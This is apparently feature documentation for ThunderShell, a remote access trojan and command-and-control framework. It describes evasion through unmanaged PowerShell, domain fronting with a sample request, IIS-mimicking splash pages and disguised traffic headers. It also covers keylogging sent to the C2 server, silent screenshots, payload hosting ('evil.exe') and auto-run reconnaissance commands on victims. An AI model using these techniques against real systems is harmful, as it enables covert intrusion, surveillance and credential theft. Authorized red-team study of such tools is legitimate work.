### Advantage Against Detection

The "core" RAT does not require a second stage to be injected and loaded into memory.

### Delivery Of Arbitrary Files

Everything that is placed in the `download` folder can be downloaded from the web server. For example, 
`/opt/ThunderShell/download/evil.exe` will be available at: `http://192.168.1.5:8080/evil.exe`

### Domain Fronting

When the `domain-fronting` variable is set to `on`, the following `domain-fronting-host` value will be set to the host value you choose, which should point to your C2 infrastructure. In this case, `callback-url` should point to the website you are using for your domain fronting.

For example, if `domain-fronting-host` is set to `myevildomain.com` and `callback-url` is set to `https://google.com`,
this will generate the following request to `https://google.com`:

```
GET /w4l3Mx8aW0 HTTP/1.1
Host: myevildomain.com
...
```

### Key Logger

The RAT contains an integrated keylogger that stores all input in memory and sends the data to your C2 server.

### Logging

ThunderShell provides typical web traffic and error logs. Chat and commands for every active session are saved for future reference. The log folder on the web interface contains shell output, keylogger feeds and screenshots sorted by date.

### Multithreading

The ThunderShell client supports threading. This allows you can execute several commands in parallel on your victim. 

### Multi Users Interface

ThunderShell can be used through the CLI and the web interface. aIt supports several users at a time on both the web interface and CLI.

### Screenshot Capability

The screenshot feature supports a multi-screen system and does not create any file on a victim machine.

### Splash Page Configuration

You can customize the "error" page that is returned for each GET request by specifying your HTML template through the 
`http-default-404` variable. The file should be placed in the `html` folder and any  dependencies such as images should be placed in the `download` folder. By default, ThunderShell mimics an IIS server and returns the default IIS server page.

### Unmanaged PowerShell

The client is using a C# unmanaged approach to execute PowerShell code. This allows the user to execute arbitrary PowerShell commands directly on the shell, without invoking `powershell.exe`.
***

### Network Traffic Formatting

(Under development) ThunderShell allows you to configure the network request performed by the client by setting arbitrary headers and changing the format of the data sent to the server.

Default profile configuration file `profile.json`:

```
{
        "headers": {
                                "X-Powered-By": "ASP.NET",
                                "X-AspNet-Version": "4.0.30319",
                                "Set-Cookie": "ASP.NET_SessionId={{random}}[32];"
                },
        "domain-fronting": "off",
        "domain-fronting-host": "google.ca",
        "autocommands": ["ipconfig", "route -nr", "netstat -ano", "ps"],
        "auto-interact": "on"
}
```

The `{{random}}[size]` syntax can be used to set arbitrary values at runtime.
